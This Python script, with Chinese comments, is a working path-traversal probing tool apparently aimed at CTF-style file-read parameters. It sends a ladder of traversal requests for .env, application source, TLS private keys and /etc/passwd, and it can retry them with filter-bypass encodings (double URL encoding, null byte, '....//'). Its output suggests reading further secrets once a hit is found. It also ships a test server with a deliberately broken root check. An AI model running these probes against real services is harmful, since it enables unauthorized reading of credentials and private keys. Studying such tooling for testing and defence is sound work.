#!/usr/bin/env python3
"""fileparam.py —— 读文件型参数（path=/file=/asset=）的越界与穿越探测

【触发条件（只看观察到的形状）】
  · 接口形如 `GET /api/assets?path=catalog/a.txt`、`/download?file=..`、
    `/static?name=..`：**客户端传一个相对路径**，服务端拼根目录后读文件；
  · 正常文件可读；越界时回 403 `outside_*`/404/空体；
  · 响应里能读到源码/配置（`import`、`[core]`、`root:x:`、`FLAG{`）。

【核心判据】
  · 403 只说明"跳出了它认为的根"，不说明"路径被清洗"：常见 bug 是
    校验用 APP_ROOT、拼路径用 PUBLIC_ROOT，于是 `../` 在整个应用目录内合法。
  · 判别顺序必须固定，否则把"文件不存在"误读成"被拦截"：
      ① 已知可读文件（基线，确认 200 + 内容）
      ② 不存在文件（基线，确认 404/403 的文案）
      ③ 同层越界（../secret/…）→ ④ 上层（../app.py、../.env）
      ⑤ 出根（../../etc/passwd，作为"根边界在哪"的标尺）
  · 编码变体只在前几档全 403 时才上（`%2e%2e%2f`、`....//`、`..%5c`、
    双编码）：它们是"过滤器在解码前匹配"的绕过，不是第一发。

用法:
  fileparam.py probe --url 'http://h/api/assets?path={P}' --known 'catalog/keyboard.txt' \
      [--header 'X-Session-Token: ...'] [--ladder '../secret/flag.txt,../app.py,../.env'] \
      [--encodings]
  fileparam.py --selftest
退出码: 0 读到越界内容（打印文件名与预览）/ 3 全部被拦或无差异 / 1 输入错误
"""
from __future__ import annotations

import argparse
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

DEFAULT_LADDER = [
    "../secret/flag.txt",
    "../flag.txt",
    "../app.py",
    "../main.py",
    "../.env",
    "../init.sql",
    "../config.py",
    "../certs/server.key",
    "../../etc/passwd",
]

CONTENT_SIGNS = [
    (re.compile(rb"^[A-Za-z0-9_\-]{2,24}\{[ -~]{3,}\}", re.M), "flag"),
    (re.compile(rb"import |from \w+ import |def \w+\("), "python-source"),
    (re.compile(rb"root:[x*]?:"), "passwd"),
    (re.compile(rb"\[(?:core|database|server)\]|SECRET_KEY|DB_PASSWORD", re.I), "config"),
    (re.compile(rb"-----BEGIN (?:RSA )?PRIVATE KEY-----"), "private-key"),
    (re.compile(rb"<html|<!DOCTYPE"), "html"),
]


def fetch(url: str, headers: dict, timeout: int = 15) -> tuple[int, bytes]:
    req = urllib.request.Request(url, headers={"User-Agent": "fileparam/1", **headers})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read()
        except Exception:  # noqa: BLE001
            return e.code, b""
    except Exception as e:  # noqa: BLE001
        return 0, str(e).encode()


def classify(body: bytes, baseline: bytes) -> str:
    for rx, name in CONTENT_SIGNS:
        if rx.search(body):
            return name
    if body and body != baseline and len(body) > 8 and b"not found" not in body.lower():
        return "diff"
    return ""


def encodings(path: str) -> list[tuple[str, str]]:
    out = [(path, "plain")]
    out.append((urllib.parse.quote(path, safe=""), "urlencode"))
    out.append((path.replace("../", "%2e%2e%2f"), "dot-encoded"))
    out.append((path.replace("../", "..%2f"), "slash-encoded"))
    out.append((path.replace("../", "....//"), "double-dot-slash"))
    out.append((path.replace("../", "..%5c"), "backslash"))
    out.append((urllib.parse.quote(urllib.parse.quote(path, safe=""), safe=""), "double-urlencode"))
    out.append((path.replace("../", "..;/"), "semicolon"))
    out.append((path.replace("../", "..%00/"), "null-byte"))
    return out


def probe(a) -> int:
    headers = {}
    for h in a.header or []:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()
    if a.cookie:
        headers["Cookie"] = a.cookie

    def url_for(p: str) -> str:
        if "{P}" in a.url:
            return a.url.replace("{P}", urllib.parse.quote(p, safe=""))
        return a.url + ("&" if "?" in a.url else "?") + f"path={urllib.parse.quote(p, safe='')}"

    # ① 已知可读（没有 --known 就跳过基线，但仍记录）
    known_body = b""
    if a.known:
        st, body = fetch(url_for(a.known), headers)
        known_body = body
        print(f"[base] known={a.known!r} → {st}, {len(body)}B, kind={classify(body, b'') or '-'}")
        if st != 200:
            print("  [warn] 已知文件都不 200：会话/头/路径有一个不对，先修基线再谈穿越")
    # ② 不存在
    st404, body404 = fetch(url_for("../__nope__/zzz.txt"), headers)
    print(f"[base] missing → {st404}, {len(body404)}B : {body404[:80]!r}")

    hits = []
    ladder = [x.strip() for x in (a.ladder or "").split(",") if x.strip()] or DEFAULT_LADDER
    for p in ladder:
        st, body = fetch(url_for(p), headers)
        kind = classify(body, body404)
        same_as_known = bool(known_body) and body == known_body
        mark = ""
        if st == 200 and kind and kind not in ("html",) and not same_as_known:
            mark = "HIT"
            hits.append((p, kind, body))
        print(f"  [{'HIT' if mark else '---'}] {p:<28} {st} {len(body):>6}B kind={kind or '-'}"
              + ("  (与已知文件同内容)" if same_as_known else ""))
        if mark and a.stop_on_hit:
            break

    # ③ 编码变体：仅在常规全灭时
    if not hits and a.encodings:
        print("[enc] 常规穿越被拦，试编码变体")
        for p in ladder[:4]:
            for enc, name in encodings(p):
                if name == "plain":
                    continue
                st, body = fetch(url_for(enc), headers)
                kind = classify(body, body404)
                if st == 200 and kind and kind != "html":
                    print(f"  [HIT-ENC] {name:<14} {enc:<40} {st} {len(body)}B kind={kind}")
                    hits.append((enc, kind, body))
                    break

    if hits:
        p, kind, body = hits[0]
        print(f"\n[HIT] 越界可读：{p}  ({kind}, {len(body)}B)")
        print("  --- 预览 ---")
        print(body[:a.preview].decode("utf-8", "replace"))
        if kind in ("python-source", "config"):
            print("\n[next] 读源码后按真实根目录换更短路径；同时试读 init.sql / .env / TLS 私钥，"
                  "确认是否任意文件读（影响面比 flag 大）。")
        return 0
    print("\n[miss] 没有读到越界内容。判别顺序建议：\n"
          "  1) 确认已知文件 200（会话/自定义头是否齐）；\n"
          "  2) 若 `../` 全 403，就读 `../<应用入口文件>` 确认根到底在哪（有的根是 /app/public）；\n"
          "  3) 若 403 文案随深度变化，用深度二分找边界；\n"
          "  4) 再上编码/绝对路径/符号链接变体；仍无 → 这个参数不是文件读 sink。")
    return 3


def selftest() -> int:
    import http.server
    import os
    import tempfile
    import threading

    fails = 0

    def chk(name, cond, extra=""):
        nonlocal fails
        print(f"[{'PASS' if cond else 'FAIL'}] {name}{(' ' + extra) if extra else ''}")
        if not cond:
            fails += 1

    td = tempfile.TemporaryDirectory()
    root = td.name
    pub = os.path.join(root, "public")
    secret_dir = os.path.join(root, "secret")
    os.makedirs(os.path.join(pub, "catalog"))
    os.makedirs(secret_dir)
    secret = b"TEST{file_param_traversal_ok}"
    open(os.path.join(secret_dir, "flag.txt"), "wb").write(secret)
    open(os.path.join(pub, "catalog", "keyboard.txt"), "wb").write(b"hello catalog")
    open(os.path.join(root, "app.py"), "wb").write(b"import os\nSECRET_KEY='x'\n")

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            q = urllib.parse.urlparse(self.path).query
            params = urllib.parse.parse_qs(q)
            p = (params.get("path") or [""])[0]
            if self.headers.get("X-Session-Token") != "tok":
                self.send_response(401)
                self.end_headers()
                return
            cand = os.path.normpath(os.path.join(pub, p))
            if not cand.startswith(root):
                self.send_response(403)
                self.end_headers()
                self.wfile.write(b"outside_challenge")
                return
            if not os.path.isfile(cand):
                self.send_response(404)
                self.end_headers()
                self.wfile.write(b"not found")
                return
            data = open(cand, "rb").read()
            self.send_response(200)
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def log_message(self, *args):  # noqa: D401
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    try:
        # 正例
        class A:
            url = f"http://127.0.0.1:{srv.server_address[1]}/api/assets?path={{P}}"
            known = "catalog/keyboard.txt"
            header = ["X-Session-Token: tok"]
            cookie = ""
            ladder = "../secret/flag.txt,../app.py,../../etc/passwd"
            encodings = False
            stop_on_hit = True
            preview = 400
        rc = probe(A())
        chk("越界读命中", rc == 0, f"rc={rc}")

        # 负例：无会话 + 错误路径 → 3
        class B(A):
            pass
        b = B()
        b.header = ["X-Session-Token: wrong"]
        b.ladder = "../secret/flag.txt"
        rc = probe(b)
        chk("错误会话不误报", rc == 3, f"rc={rc}")

        # 负例：不存在的文件
        class C(A):
            pass
        c = C()
        c.known = ""
        c.header = ["X-Session-Token: tok"]
        c.ladder = "catalog/none.txt,data/none.txt"
        rc = probe(c)
        chk("无越界时如实返回 3", rc == 3, f"rc={rc}")
    finally:
        srv.shutdown()
        td.cleanup()

    print(f"\n{'全部通过' if not fails else f'失败 {fails} 个'}")
    return 0 if not fails else 1


def _cli() -> int:
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="读文件型参数的穿越/越界探测")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("probe")
    p.add_argument("--url", required=True, help="含 {P} 的 URL，或直接给基础 URL")
    p.add_argument("--known", default="", help="已知可读的相对路径（基线）")
    p.add_argument("--ladder", default="", help="自定义穿越路径，逗号分隔")
    p.add_argument("--header", action="append", default=[])
    p.add_argument("--cookie", default="")
    p.add_argument("--encodings", action="store_true", help="常规全灭时再上编码变体")
    p.add_argument("--preview", type=int, default=500)
    p.add_argument("--stop-on-hit", action="store_true", default=True)
    p.set_defaults(fn=probe)
    a = ap.parse_args()
    return a.fn(a)


if __name__ == "__main__":
    sys.exit(_cli())
